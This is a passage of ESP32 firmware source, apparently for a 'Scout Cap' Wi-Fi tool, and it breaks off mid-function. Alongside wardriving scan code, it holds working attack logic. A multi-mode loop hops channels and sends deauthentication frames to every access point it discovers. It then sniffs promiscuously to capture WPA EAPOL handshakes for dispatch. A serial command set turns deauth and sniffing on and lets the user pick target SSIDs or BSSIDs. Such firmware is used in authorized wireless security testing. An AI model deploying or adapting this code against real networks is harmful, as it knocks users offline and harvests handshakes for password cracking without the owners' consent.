    outPrintf("WARD|tick|scan_ch=%u|n=%d|sent=%d\n", (unsigned)repCh, n, sent);
  }
  setLed(C_OFF);
  if (origin && origin->framed) {
    sendEvt(*origin, "INFO", "ch=" + String(repCh) + "|sent=" + String(sent));
  }
  return sent;
}

static int performScanOneChannel(bool sendOverEspNow, const CmdFrame *origin) {
  return performWardBatchScan(sendOverEspNow, origin);
}

static int performFullScanAllChannels(bool sendOverEspNow, const CmdFrame &origin) {
  setLed(C_BLUE);
  int n    = WiFi.scanNetworks(false, true, false, 900, 0);
  int sent = 0;
  if (n > 0 && sendOverEspNow) {
    for (int i = 0; i < n; ++i) {
      const uint8_t *bssid = WiFi.BSSID(i);
      int32_t rssi = WiFi.RSSI(i);
      if (!shouldSendWardAp(bssid, rssi, millis())) continue;
      recordWardApSent(bssid, rssi, millis());
      struct_message msg = {};
      WiFi.BSSIDstr(i).toCharArray(msg.bssid, sizeof(msg.bssid));
      WiFi.SSID(i).toCharArray(msg.ssid, sizeof(msg.ssid));
      authToShortString(WiFi.encryptionType(i)).toCharArray(msg.encryptionType, sizeof(msg.encryptionType));
      msg.channel = (int32_t)WiFi.channel(i);
      msg.rssi    = rssi;
      msg.boardID = (int)msg.channel;
      sendEspNowAp(msg, (uint8_t)msg.channel);
      sent++;
      apSentTotal++;
      outPrintf("WARD|scan_ch=%ld|ap_ch=%ld|rssi=%ld|enc=%s|bssid=%s|ssid=%s\n",
                (long)msg.channel, (long)msg.channel, (long)msg.rssi,
                msg.encryptionType, msg.bssid, msg.ssid);
    }
  }
  WiFi.scanDelete();
  setLed(C_OFF);
  sendEvt(origin, "DONE", "sent=" + String(sent) + "|n=" + String(n));
  return sent;
}

static void wardriveScan() {
  if (!scanRunning) return;
  unsigned long now = millis();
  if (!manualScanPending && now - t_lastScan < scanInterval) return;
  manualScanPending = false;
  performWardBatchScan(true, nullptr);
  t_lastScan = millis();
}


// ─────────────────────────────────────────────
// 20. SNIFF / HANDSHAKE CAPTURE HELPERS
// ─────────────────────────────────────────────
static void maybeSniffHandshakeAfterDeauth(bool didDeauth, uint8_t ch) {
  if (!sniffEnabled || !didDeauth) return;
  outPrintln("=== Waiting for EAPOL + Beacon ===");
  resetCaptureState();
  setLed(C_GREEN);
  esp_wifi_set_promiscuous_rx_cb(&wifi_sniffer_packet_handler);
  esp_wifi_set_promiscuous(true);

  unsigned long startSniff = millis();
  while (!allFramesCollected && millis() - startSniff < sniffTimeoutMs) delay(5);

  if (!allFramesCollected) {
    outPrintln("=== Timeout sniff. ===");
    esp_wifi_set_promiscuous(false);
    resetCaptureState();
    setBandForChannel(ch);
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    setLed(C_OFF);
    return;
  }
  dispatchCapturedHandshake(ch);
  setLed(C_OFF);
}

static void sniffOnlyOneChannel(uint8_t ch) {
  setBandForChannel(ch);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  resetCaptureState();
  setLed(C_GREEN);
  esp_wifi_set_promiscuous_rx_cb(&wifi_sniffer_packet_handler);
  esp_wifi_set_promiscuous(true);

  unsigned long startSniff = millis();
  while (!allFramesCollected && millis() - startSniff < sniffTimeoutMs) delay(5);

  if (!allFramesCollected) {
    outPrintln("=== Timeout sniff. ===");
    esp_wifi_set_promiscuous(false);
    resetCaptureState();
    setLed(C_OFF);
    return;
  }
  dispatchCapturedHandshake(ch);
  setLed(C_OFF);
}


// ─────────────────────────────────────────────
// 21. MULTI MODE LOOP
// ─────────────────────────────────────────────
static void multiLoop() {
  if (!scanRunning) { esp_wifi_set_promiscuous(false); return; }
  if (isSending || waitingForSendCompletion) return;

  esp_wifi_set_promiscuous(false);
  delay(1);

  uint8_t ch = channelsToHop[currentHopIndex];
  setBandForChannel(ch);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  delay(5);
  setLed(C_BLUE);
  outPrintf("\n=== Scanning & Deauth on channel %d ===\n", ch);

  int n = WiFi.scanNetworks(false, false, false, 250, ch);
  if (n > 0) {
    for (int i = 0; i < n; ++i) {
      const uint8_t *bssid = WiFi.BSSID(i);
      if (already_seen_deauth(bssid)) continue;
      outPrintf("---- AP trouve ----\n  SSID: %s\n  BSSID: %s\n"
                "  Security: %s\n  RSSI: %d dBm\n  Channel: %d\n--------------------\n",
                WiFi.SSID(i).c_str(), WiFi.BSSIDstr(i).c_str(),
                security_to_string(WiFi.encryptionType(i)), WiFi.RSSI(i), ch);
      save_mac_deauth(bssid);
      sendDeauthPacket(bssid, ch);
    }
    outPrintln("=== Waiting for EAPOL + Beacon ===");
    setLed(C_OFF);
    WiFi.scanDelete();
    resetCaptureState();
    setLed(C_GREEN);
    esp_wifi_set_promiscuous_rx_cb(&wifi_sniffer_packet_handler);
    esp_wifi_set_promiscuous(true);

    unsigned long start       = millis();
    const unsigned long sniffTimeout = 1500;
    while (!allFramesCollected && millis() - start < sniffTimeout) delay(5);

    if (!allFramesCollected) {
      outPrintln("=== Timeout sniff. ===");
      esp_wifi_set_promiscuous(false);
      resetCaptureState();
    } else {
      dispatchCapturedHandshake(ch);
    }
  } else {
    outPrintln("No AP on channel " + String(ch));
    setLed(C_CYAN);
    WiFi.scanDelete();
  }

  if (!waitingForSendCompletion)
    currentHopIndex = (currentHopIndex + 1) % NUM_HOP_CHANNELS;
  if (currentHopIndex == 0) { clear_mac_history_deauth(); }
}


// ─────────────────────────────────────────────
// 22. SERIAL FRAMED PROTOCOL HELPERS
// ─────────────────────────────────────────────
static bool parseCmdFrame(const String &line, CmdFrame &out) {
  String s = line;
  s.trim();
  out = CmdFrame{};
  if (!s.startsWith("CMD|")) return false;
  String fields[4];
  size_t cnt = 0;
  String cur = "";
  bool   esc = false;
  for (size_t i = 0; i < s.length(); ++i) {
    char c = s[i];
    if (!esc && c == '\\') { esc = true; cur += c; continue; }
    if (!esc && c == '|' && cnt < 3) { fields[cnt++] = cur; cur = ""; continue; }
    esc = false;
    cur += c;
  }
  fields[cnt++] = cur;
  if (cnt < 3) return false;
  if (!fields[0].equalsIgnoreCase("CMD")) return false;
  out.type    = fields[1];
  out.seq     = (uint8_t)fields[2].toInt();
  out.payload = (cnt >= 4) ? fields[3] : "";
  out.framed  = true;
  return true;
}

static String payloadGet(const String &payload, const char *key) {
  size_t pos = 0;
  String tok;
  while (pos <= payload.length()) {
    size_t start = pos;
    bool   esc   = false;
    tok = "";
    while (pos < payload.length()) {
      char c = payload[pos++];
      if (!esc && c == '\\') { esc = true; tok += c; continue; }
      if (!esc && c == '|')  break;
      esc = false;
      tok += c;
    }
    tok.trim();
    if (tok.length() == 0) { if (pos >= payload.length()) break; else continue; }
    int    eq = tok.indexOf('=');
    if (eq <= 0) { if (pos >= payload.length() && start == pos) break; continue; }
    String k  = tok.substring(0, eq);
    String v  = tok.substring(eq + 1);
    k.trim();
    if (k.equalsIgnoreCase(key)) return v;
    if (pos >= payload.length()) break;
  }
  return "";
}

static void sendAck(const CmdFrame &c, const String &payload) {
  if (!c.framed) return;
  outPrint("ACK|"); outPrint(c.type); outPrint("|");
  outPrint((int)c.seq); outPrint("|"); outPrintln(payload);
}
static void sendErr(const CmdFrame &c, const String &code, const String &msg) {
  if (!c.framed) return;
  outPrint("ERR|"); outPrint(c.type); outPrint("|");
  outPrint((int)c.seq); outPrint("|code="); outPrint(code);
  outPrint("|msg="); outPrintln(msg);
}
static void sendEvt(const CmdFrame &cmd, const String &type, const String &payload) {
  if (!cmd.framed) return;
  outPrint("EVT|"); outPrint(type); outPrint("|");
  outPrint((int)cmd.seq); outPrint("|"); outPrintln(payload);
}


// ─────────────────────────────────────────────
// 23. COMMAND HANDLER
// ─────────────────────────────────────────────
static void printHelp() {
  outPrintln("Commands:");
  outPrintln("  HELP");
  outPrintln("  PING              (read-only liveness check, no side effects)");
  outPrintln("  IDENT | WHOAMI    (read-only PINGEQUA brand, device & support identity)");
  outPrintln("  QUIET             (release UART1 TX GPIO7 to Hi-Z input)");
  outPrintln("  WARD ON|OFF");
  outPrintln("  WARD HISTORY <ms>");
  outPrintln("  SCANMODE FAST|FULL");
  outPrintln("  DWELL <actMin> <actMax> <passive>");
  outPrintln("  TXPACE <ms>");
  outPrintln("  RSSIDELTA <db>");
  outPrintln("  INFO");
  outPrintln("  START | STOP");
  outPrintln("  SCAN | SCAN ALL");
  outPrintln("  LIST");
  outPrintln("  SNIFF ON|OFF");
  outPrintln("  SNIFF_TIMEOUT <ms>");
  outPrintln("  DEAUTH ON|OFF");
  outPrintln("  BAND ALL|2G|5G");
  outPrintln("  CHAN SET/ADD/RESET/CLEAR");
  outPrintln("  TARGET SSID/BSSID/INDEX/CLEAR");
  outPrintln("  INTERVAL <ms>");
  outPrintln("  HISTORY <ms>");
  outPrintln("  LED OFF|ON");
  outPrintln("  FACTORY           (reset all settings to defaults)");
  outPrintln("  ESPNOW PEER <mac> / ESPNOW CH <n|0> / ESPNOW INFO");
}

static void printDeviceIdentity(bool framed, const CmdFrame *frame) {
  String mac = WiFi.macAddress();
  if (framed && frame) {
    String payload = String("brand=") + kScoutCapBrand
                   + "|device=" + kScoutCapDeviceId
                   + "|product=" + kScoutCapProduct
                   + "|hw=" + kScoutCapHardware
                   + "|hwRev=" + kScoutCapHwRev
                   + "|fw=" + kScoutCapFwVersion
                   + "|mac=" + mac
                   + "|url=" + kScoutCapFlashUrl
                   + "|support=" + kScoutCapSupportUrl;
    sendAck(*frame, payload);
  } else {
    outPrint("PINGEQUA|brand="); outPrint(kScoutCapBrand);
    outPrint("|device=");        outPrint(kScoutCapDeviceId);
    outPrint("|product=");       outPrint(kScoutCapProduct);
    outPrint("|hw=");            outPrint(kScoutCapHardware);
    outPrint("|hwRev=");         outPrint(kScoutCapHwRev);
    outPrint("|fw=");            outPrint(kScoutCapFwVersion);
    outPrint("|mac=");           outPrint(mac);
    outPrint("|url=");           outPrint(kScoutCapFlashUrl);
    outPrint("|support=");       outPrintln(kScoutCapSupportUrl);
  }
}

static void printInfoConfig(const char *title) {
  outPrint("=== "); outPrint(title); outPrintln(" ===");
  outPrint("brand: ");                   outPrintln(kScoutCapBrand);
  outPrint("product: ");                 outPrintln(kScoutCapProduct);
  outPrint("deviceId: ");                outPrintln(kScoutCapDeviceId);
  outPrintf("hardware: %s (%s)\n",       kScoutCapHardware, kScoutCapHwRev);
  outPrint("deviceMac: ");               outPrintln(WiFi.macAddress());
  outPrintf("buildDate: %s %s\n",        __DATE__, __TIME__);
  outPrint("uptimeMs: ");                outPrintln((unsigned long)millis());
  outPrint("freeHeap: ");                outPrintln((unsigned long)ESP.getFreeHeap());
  outPrint("flashUrl: ");                outPrintln(kScoutCapFlashUrl);
  outPrint("supportUrl: ");              outPrintln(kScoutCapSupportUrl);
  outPrint("scoutCapFw: ");              outPrintln(kScoutCapFwVersion);
  outPrint("scSchema: ");                outPrintln((int)kScoutCapNvsSchema);
  outPrint("uartTxMode: ");              outPrintln(uartTxAttached ? "ACTIVE" : "QUIET_HIZ");
  outPrintln("persistence: NVS");
  outPrint("wardEnabled: ");           outPrintln(wardEnabled     ? "ON" : "OFF");
  outPrint("wardHistoryReset: ");      outPrintln((long)wardHistoryReset);
  outPrint("scanRunning: ");           outPrintln(scanRunning     ? "ON" : "OFF");
  outPrint("deauthEnabled: ");         outPrintln(deauthEnabled   ? "ON" : "OFF");
  outPrint("sniffEnabled: ");          outPrintln(sniffEnabled    ? "ON" : "OFF");
  outPrint("sniffSendEspNowEnabled: ");outPrintln(sniffSendEspNowEnabled ? "ON" : "OFF");
  outPrint("sniffTimeoutMs: ");        outPrintln((long)sniffTimeoutMs);
  outPrint("scanInterval: ");          outPrintln((long)scanInterval);
  outPrint("historyReset: ");          outPrintln((long)historyReset);
  outPrint("bandMode: ");
  outPrintln((bandMode == BAND_ALL) ? "ALL" : (bandMode == BAND_2G) ? "2G" : "5G");

  outPrint("targetSSID: ");
  if (!targetSSIDSet || targetSSIDCount == 0) {
    outPrintln("(none)");
  } else {
    for (size_t i = 0; i < targetSSIDCount; ++i) {
      outPrint(targetSSIDs[i]);
      if (i + 1 < targetSSIDCount) outPrint(",");
    }
    outPrintln();
  }
  outPrint("targetBSSID: ");
  if (targetBSSIDSet) {
    char tb[18];
    sprintf(tb, "%02X:%02X:%02X:%02X:%02X:%02X",
            targetBSSID[0], targetBSSID[1], targetBSSID[2],
            targetBSSID[3], targetBSSID[4], targetBSSID[5]);
    outPrintln(tb);
  } else {
    outPrintln("(none)");
  }
  outPrint("targetIndexCount: "); outPrintln((int)targetBSSIDCount);
  outPrint("targetIndexList: ");
  if (targetBSSIDCount == 0) {
    outPrintln("(none)");
  } else {
    for (size_t i = 0; i < targetBSSIDCount; ++i) {
      char mb[18];
      sprintf(mb, "%02X:%02X:%02X:%02X:%02X:%02X",
              targetBSSIDList[i][0], targetBSSIDList[i][1], targetBSSIDList[i][2],
              targetBSSIDList[i][3], targetBSSIDList[i][4], targetBSSIDList[i][5]);
      outPrint(mb);
      if (i + 1 < targetBSSIDCount) outPrint(",");
    }
    outPrintln();
  }
  outPrint("espnowPeer: ");
  char b[18];
  sprintf(b, "%02X:%02X:%02X:%02X:%02X:%02X",
          espNowPeerMac[0], espNowPeerMac[1], espNowPeerMac[2],
          espNowPeerMac[3], espNowPeerMac[4], espNowPeerMac[5]);
  outPrintln(b);
  outPrint("espnowTxChannel: "); outPrintln((int)espNowChannel);
  outPrint("channels("); outPrint((int)activeChannelCount); outPrint("): ");
  for (size_t i = 0; i < activeChannelCount; ++i) {
    outPrint((int)activeChannels[i]);
    if (i + 1 < activeChannelCount) outPrint(",");
  }
  outPrintln();
  outPrint("scanMode: ");     outPrintln((wardScanMode == WARD_SCAN_FAST) ? "FAST" : "FULL");
  outPrintf("dwellMs: %u/%u/%u\n", (unsigned)wardActiveMinMs, (unsigned)wardActiveMaxMs, (unsigned)wardPassiveMs);
  outPrint("txPaceMs: ");     outPrintln((unsigned)wardTxPaceMs);
  outPrint("rssiDeltaDb: ");  outPrintln((unsigned)wardRssiDeltaDb);
  outPrint("lastCycleMs: ");  outPrintln((unsigned long)lastWardCycleMs);
  outPrint("apSentTotal: ");  outPrintln((unsigned long)apSentTotal);
}

static bool isKnownCommand(const String &upper, bool framed, const CmdFrame &frame) {
  if (framed) {
    return frame.type.equalsIgnoreCase("HELP")
        || frame.type.equalsIgnoreCase("PING")
        || frame.type.equalsIgnoreCase("IDENT")
        || frame.type.equalsIgnoreCase("WHOAMI")
        || frame.type.equalsIgnoreCase("QUIET")
        || frame.type.equalsIgnoreCase("INFO")
        || frame.type.equalsIgnoreCase("CONFIG")
        || frame.type.equalsIgnoreCase("FACTORY")
        || frame.type.equalsIgnoreCase("RESET")
        || frame.type.equalsIgnoreCase("SCAN")
        || frame.type.equalsIgnoreCase("SCAN_ALL")
        || frame.type.equalsIgnoreCase("LIST")
        || frame.type.equalsIgnoreCase("WARD")
        || frame.type.equalsIgnoreCase("SCANMODE")
        || frame.type.equalsIgnoreCase("DWELL")
        || frame.type.equalsIgnoreCase("TXPACE")
        || frame.type.equalsIgnoreCase("RSSIDELTA")
        || frame.type.equalsIgnoreCase("START")
        || frame.type.equalsIgnoreCase("STOP")
        || frame.type.equalsIgnoreCase("SNIFF")
        || frame.type.equalsIgnoreCase("SNIFF_SEND")
        || frame.type.equalsIgnoreCase("DEAUTH")
        || frame.type.equalsIgnoreCase("HISTORY")
        || frame.type.equalsIgnoreCase("ESPNOW");
  }
  return upper == "HELP"
      || upper == "PING"
      || upper == "IDENT" || upper == "WHOAMI"
      || upper == "QUIET"
      || upper == "INFO" || upper == "CONFIG"
      || upper == "FACTORY" || upper == "RESET"
      || upper.startsWith("WARD HISTORY ")
      || upper == "WARD ON" || upper == "WARD OFF"
      || upper == "SCANMODE FAST" || upper == "SCANMODE FULL"
      || upper.startsWith("DWELL ")
      || upper.startsWith("TXPACE ")
      || upper.startsWith("RSSIDELTA ")
      || upper == "START" || upper == "STOP"
      || upper == "LIST"
      || upper == "SNIFF ON" || upper == "SNIFF OFF"
      || upper == "SNIFF_SEND ON" || upper == "SNIFF_SEND OFF"
      || upper.startsWith("SNIFF_TIMEOUT ")
      || upper == "LED OFF" || upper == "LED ON"
      || upper == "HISTORY CLEAR"
      || upper == "DEAUTH ON" || upper == "DEAUTH OFF"
      || upper.startsWith("INTERVAL ")
      || upper.startsWith("HISTORY ")
      || upper == "BAND ALL" || upper == "BAND 2G" || upper == "BAND 5G"
      || upper == "CHAN RESET" || upper == "CHAN CLEAR"
      || upper.startsWith("CHAN SET ") || upper.startsWith("MULTI CHAN_SET ")
      || upper.startsWith("CHAN ADD ")
      || upper == "SCAN" || upper == "SCAN ALL"
      || upper.startsWith("TARGET CLEAR")
      || upper.startsWith("TARGET SSID ")
      || upper.startsWith("TARGET BSSID ")
      || upper.startsWith("TARGET INDEX ")
      || upper.startsWith("ESPNOW ");
}

struct UartReplyGuard {
  bool active;
  explicit UartReplyGuard(bool enable) : active(enable) {
    if (active) {
      uartReplyEnabled = true;
      t_lastUartCmdMs  = millis();
    }
  }
  ~UartReplyGuard() {
    if (active) {
      if (uartTxAttached) {
        SerialUART.flush(true);
      }
      t_lastUartCmdMs  = millis();
      uartReplyEnabled = false;
    }
  }
};

static void handleCommand(const String &line, CmdOrigin origin) {
  String cmd   = line;
  cmd.trim();
  if (cmd.length() == 0) return;
  String upper = cmd;
  upper.toUpperCase();

  CmdFrame frame;
  bool framed = parseCmdFrame(cmd, frame);

  // Quietly ignore unrecognized UART1 traffic so non-C5 host traffic on ADV G5
  // never wakes GPIO7 TX.
  if (origin == ORIGIN_UART && !isKnownCommand(upper, framed, frame)) {
    return;
  }

  auto ack = [&](const String &p = "") { if (framed) sendAck(frame, p); };
  auto err = [&](const String &code, const String &msg) {
    if (framed) sendErr(frame, code, msg);
    else outPrintln("ERR " + code + " " + msg);
  };

  // QUIET: immediately return UART1 TX (GPIO7) to Hi-Z input
  if (upper == "QUIET" || (framed && frame.type.equalsIgnoreCase("QUIET"))) {
    if (origin == ORIGIN_UART) {
      if (uartTxAttached) {
        uartReplyEnabled = true;
        if (framed) sendAck(frame, "quiet=1");
        else outPrintln("OK QUIET");
        uartReplyEnabled = false;
        uartTxDetach();
      }
    } else {
      uartTxDetach();
      if (framed) ack("quiet=1");
      else outPrintln("UART TX: QUIET (Hi-Z)");
    }
    return;
  }

  UartReplyGuard uartGuard(origin == ORIGIN_UART);

  // PING: read-only liveness check with zero side effects
  if (upper == "PING" || (framed && frame.type.equalsIgnoreCase("PING"))) {
    if (framed) ack(String("pong=1|fw=") + kScoutCapFwVersion);
    else { outPrint("PONG scoutCapFw="); outPrintln(kScoutCapFwVersion); }
    return;
  }

  // IDENT / WHOAMI: read-only PINGEQUA brand, device & aftersales identity
  if (upper == "IDENT" || upper == "WHOAMI"
      || (framed && (frame.type.equalsIgnoreCase("IDENT")
                  || frame.type.equalsIgnoreCase("WHOAMI")))) {
    printDeviceIdentity(framed, &frame);
    return;
  }

  // HELP
  if (upper == "HELP" || (framed && frame.type.equalsIgnoreCase("HELP"))) {
    printHelp(); ack("ok"); return;
  }

  // INFO / CONFIG
  if (upper == "INFO" || upper == "CONFIG"
      || (framed && (frame.type.equalsIgnoreCase("INFO")
                  || frame.type.equalsIgnoreCase("CONFIG")))) {
    printInfoConfig("Info"); ack("ok"); return;
  }

  // FACTORY RESET
  if (upper == "FACTORY" || upper == "RESET"
      || (framed && (frame.type.equalsIgnoreCase("FACTORY")
                  || frame.type.equalsIgnoreCase("RESET")))) {
    resetState();
    outPrintln("Factory reset. All state cleared.");
    ack("ok"); return;
  }

  // Framed-only scan/list
  if (framed) {
    if (frame.type.equalsIgnoreCase("SCAN")) {
      if (activeChannelCount == 0) { sendErr(frame, "EMPTY", "no_channels"); return; }
      gWardStateEpoch++;
      sendAck(frame, "ok"); scanSelectedChannelsSilent(); sendListFramed(frame); return;
    }
    if (frame.type.equalsIgnoreCase("SCAN_ALL")) {
      gWardStateEpoch++;
      sendAck(frame, "ok"); scanAllSilent(); sendListFramed(frame); return;
    }
    if (frame.type.equalsIgnoreCase("LIST")) {
      sendAck(frame, "ok"); sendListFramed(frame); return;
    }
  }

  // WARD HISTORY <ms>
  if (upper.startsWith("WARD HISTORY ")) {
    long v = 0;
    if (!parseStrictInt(cmd.substring(13), v) || v < 0 || v > 3600000L) {
      err("OUT_OF_RANGE", "0..3600000"); return;
    }
    wardHistoryReset = (unsigned long)v;
    gWardStateEpoch++;
    if (framed) ack("ms=" + String(wardHistoryReset));
    else outPrintln("wardHistoryReset updated.");
    saveState(); return;
  }

  // SCANMODE FAST|FULL
  if (upper == "SCANMODE FAST" || upper == "SCANMODE FULL"
      || (framed && frame.type.equalsIgnoreCase("SCANMODE"))) {
    String m = framed ? payloadGet(frame.payload, "mode") : cmd.substring(9);
    m.trim(); m.toUpperCase();
    if (m != "FAST" && m != "FULL") { err("BAD_MODE", "FAST|FULL"); return; }
    wardScanMode  = (m == "FAST") ? WARD_SCAN_FAST : WARD_SCAN_FULL;
    wardBatchStep = 0;
    dfsHotCursor  = 0;
    dfsColdCursor = 0;
    gWardStateEpoch++;
    if (framed) ack("mode=" + m);
    else { outPrint("ScanMode: "); outPrintln(m); }
    saveState(); return;
  }

  // DWELL <actMin> <actMax> <passive>
  if (upper.startsWith("DWELL ") || (framed && frame.type.equalsIgnoreCase("DWELL"))) {
    String args = framed ? frame.payload : cmd.substring(6);
    args.trim();
    long vMin = 0, vMax = 0, vPas = 0;
    bool parsedOk = false;
    if (framed && args.indexOf("min=") >= 0) {
      parsedOk = parseStrictInt(payloadGet(args, "min"), vMin)
              && parseStrictInt(payloadGet(args, "max"), vMax)
              && parseStrictInt(payloadGet(args, "pas"), vPas);
    } else {
      int sp1 = args.indexOf(' ');
      if (sp1 > 0) {
        String t1 = args.substring(0, sp1);
        String rem1 = args.substring(sp1 + 1); rem1.trim();
        int sp2 = rem1.indexOf(' ');
        if (sp2 > 0) {
          String t2 = rem1.substring(0, sp2);
          String t3 = rem1.substring(sp2 + 1); t3.trim();
          parsedOk = parseStrictInt(t1, vMin)
                  && parseStrictInt(t2, vMax)
                  && parseStrictInt(t3, vPas);
        }
      }
    }
    if (!parsedOk) {
      err("BAD_ARGS", "DWELL <actMin> <actMax> <passive>"); return;
    }
    if (vMin < 10 || vMin > 500 || vMax < vMin || vMax < 20 || vMax > 1000 || vPas < 50 || vPas > 1000) {
      err("OUT_OF_RANGE", "min=10..500 max=20..1000 pas=50..1000"); return;
    }
    wardActiveMinMs = (uint16_t)vMin;
    wardActiveMaxMs = (uint16_t)vMax;
    wardPassiveMs   = (uint16_t)vPas;
    gWardStateEpoch++;
    if (framed) ack("dwell=" + String(wardActiveMinMs) + "/" + String(wardActiveMaxMs) + "/" + String(wardPassiveMs));
    else outPrintf("Dwell: %u/%u/%u ms\n", (unsigned)wardActiveMinMs, (unsigned)wardActiveMaxMs, (unsigned)wardPassiveMs);
    saveState(); return;
  }

  // TXPACE <ms>
  if (upper.startsWith("TXPACE ") || (framed && frame.type.equalsIgnoreCase("TXPACE"))) {
    String val = framed ? payloadGet(frame.payload, "ms") : cmd.substring(7);
    long v = 0;
    if (!parseStrictInt(val, v) || v < 0 || v > 100) { err("OUT_OF_RANGE", "0..100"); return; }
    wardTxPaceMs = (uint16_t)v;
    gWardStateEpoch++;
    if (framed) ack("ms=" + String(wardTxPaceMs));
    else outPrintf("TxPace: %u ms\n", (unsigned)wardTxPaceMs);
    saveState(); return;
  }

  // RSSIDELTA <db>
  if (upper.startsWith("RSSIDELTA ") || (framed && frame.type.equalsIgnoreCase("RSSIDELTA"))) {
    String val = framed ? payloadGet(frame.payload, "db") : cmd.substring(10);
    long v = 0;
    if (!parseStrictInt(val, v) || v < 0 || v > 40) { err("OUT_OF_RANGE", "0..40"); return; }
    wardRssiDeltaDb = (uint8_t)v;
    gWardStateEpoch++;
    if (framed) ack("db=" + String(wardRssiDeltaDb));
    else outPrintf("RssiDelta: %u dB\n", (unsigned)wardRssiDeltaDb);
    saveState(); return;
  }

  // WARD ON|OFF
  if (upper.startsWith("WARD ") || (framed && frame.type.equalsIgnoreCase("WARD"))) {
    String a = framed ? payloadGet(frame.payload, "state") : cmd.substring(5);
    a.trim(); a.toUpperCase();
    wardEnabled = (a == "ON");
    if (wardEnabled) {
      deauthEnabled = false;
      sniffEnabled = false;
      sniffSendEspNowEnabled = false;
    }
    if (framed) ack("state=" + String(wardEnabled ? "ON" : "OFF"));
    else { outPrint("Ward: "); outPrintln(wardEnabled ? "ON" : "OFF"); }
    saveState(); return;
  }

  // START / STOP
  if (upper == "START" || (framed && frame.type.equalsIgnoreCase("START"))) {
    scanRunning = true; t_lastClear = millis();
    if (framed) ack("ok"); else outPrintln("Scan START");
    saveState(); return;
  }
  if (upper == "STOP" || (framed && frame.type.equalsIgnoreCase("STOP"))) {
    scanRunning = false;
    if (framed) ack("ok"); else outPrintln("Scan STOP");
    saveState(); return;
  }

  // LIST
  if (upper == "LIST") { listLastScan(); ack("ok"); return; }

  // SNIFF ON|OFF
  if (upper.startsWith("SNIFF ") || upper.startsWith("SNIFF_SEND ")
      || (framed && (frame.type.equalsIgnoreCase("SNIFF")
                  || frame.type.equalsIgnoreCase("SNIFF_SEND")))) {
    int    offset = upper.startsWith("SNIFF_SEND ") ? 11 : 6;
    String a      = framed ? payloadGet(frame.payload, "state") : cmd.substring(offset);
    a.trim(); a.toUpperCase();
    sniffEnabled = sniffSendEspNowEnabled = (a == "ON");
    if (sniffEnabled) { wardEnabled = false; }
    if (framed) ack("state=" + String(sniffEnabled ? "ON" : "OFF"));
    else { outPrint("Sniff: "); outPrintln(sniffEnabled ? "ON" : "OFF"); }
    saveState(); return;
  }

  // SNIFF_TIMEOUT <ms>
  if (upper.startsWith("SNIFF_TIMEOUT ")) {
    long v = 0;
    if (!parseStrictInt(cmd.substring(14), v) || v < 100L || v > 60000L) {
      err("OUT_OF_RANGE", "100..60000"); return;
    }
    sniffTimeoutMs = (unsigned long)v;
    if (framed) ack("ms=" + String(sniffTimeoutMs));
    else outPrintln("sniffTimeout updated.");
    saveState(); return;
  }

  // LED ON|OFF (protocol-compatible; GPIO27 untouched on Scout Cap)
  if (upper == "LED OFF") { ledEnabled = false; ack("off"); saveState(); return; }
  if (upper == "LED ON")  { ledEnabled = true;  ack("on");  saveState(); return; }

  // HISTORY CLEAR
  if (upper == "HISTORY CLEAR" || (framed && frame.type.equalsIgnoreCase("HISTORY"))) {
    clear_mac_history(); clear_mac_history_deauth();
    gWardStateEpoch++;
    if (framed) ack("ok"); else outPrintln("MAC history cleared."); return;
  }

  // DEAUTH ON|OFF
  if (upper.startsWith("DEAUTH ") || (framed && frame.type.equalsIgnoreCase("DEAUTH"))) {
    String a = framed ? payloadGet(frame.payload, "state") : cmd.substring(7);
    a.trim(); a.toUpperCase();
    deauthEnabled = (a == "ON");
    if (deauthEnabled) { wardEnabled = false; }
    if (framed) ack("state=" + String(deauthEnabled ? "ON" : "OFF"));
    else { outPrint("Deauth: "); outPrintln(deauthEnabled ? "ON" : "OFF"); }
    saveState(); return;
  }

  // INTERVAL <ms>
  if (upper.startsWith("INTERVAL ")) {
    scanInterval = (unsigned long)cmd.substring(9).toInt();
    if (framed) ack("ms=" + String(scanInterval));
    else outPrintln("scanInterval updated.");
    saveState(); return;
  }

  // HISTORY <ms>
  if (upper.startsWith("HISTORY ")) {
    historyReset = (unsigned long)cmd.substring(8).toInt();
    if (framed) ack("ms=" + String(historyReset));
    else outPrintln("historyReset updated.");
    saveState(); return;
  }

  // BAND ALL|2G|5G
  if (upper == "BAND ALL") { bandMode = BAND_ALL; resetActiveChannels(); gWardStateEpoch++; if (framed) ack("mode=ALL"); else outPrintln("Band: ALL"); saveState(); return; }
  if (upper == "BAND 2G")  { bandMode = BAND_2G;  resetActiveChannels(); gWardStateEpoch++; if (framed) ack("mode=2G");  else outPrintln("Band: 2G");  saveState(); return; }
  if (upper == "BAND 5G")  { bandMode = BAND_5G;  resetActiveChannels(); gWardStateEpoch++; if (framed) ack("mode=5G");  else outPrintln("Band: 5G");  saveState(); return; }

  // CHAN
  if (upper == "CHAN RESET") { resetActiveChannels(); gWardStateEpoch++; ack("ok"); if (!framed) outPrintln("Channels reset."); saveState(); return; }
  if (upper == "CHAN CLEAR") { activeChannelCount = 0; channelIndex = 0; gWardStateEpoch++; ack("ok"); if (!framed) outPrintln("Channels cleared."); saveState(); return; }
  if (upper.startsWith("CHAN SET ") || upper.startsWith("MULTI CHAN_SET ")) {
    int off = upper.startsWith("MULTI CHAN_SET ") ? 15 : 9;
    addChannelsFromList(cmd.substring(off), true);
    updateBandModeFromActiveChannels();
    gWardStateEpoch++;
    ack("ok"); if (!framed) outPrintln("Channels set."); saveState(); return;
  }
  if (upper.startsWith("CHAN ADD ")) {
    addChannelsFromList(cmd.substring(9), false);
    updateBandModeFromActiveChannels();
    gWardStateEpoch++;
    ack("ok"); if (!framed) outPrintln("Channels added."); saveState(); return;
  }

  // SCAN / SCAN ALL
  if (upper == "SCAN") {
    gWardStateEpoch++;
    if (!framed) outPrintln("Manual scan requested.");
    scanSelectedChannelsSilent(); listLastScan(); ack("ok"); return;
  }
  if (upper == "SCAN ALL") {
    gWardStateEpoch++;
    if (!framed) outPrintln("Full scan requested (REFERENCE).");
    scanAllSilent(); listLastScan(); ack("ok"); return;
  }

  // TARGET
  if (upper.startsWith("TARGET CLEAR")) {
    targetSSIDSet = targetBSSIDSet = false;
    targetSSIDCount = targetBSSIDCount = 0;
    ack("ok"); if (!framed) outPrintln("Targets cleared."); saveState(); return;
  }
  if (upper.startsWith("TARGET SSID ")) {
    String ssids = cmd.substring(12); ssids.trim();
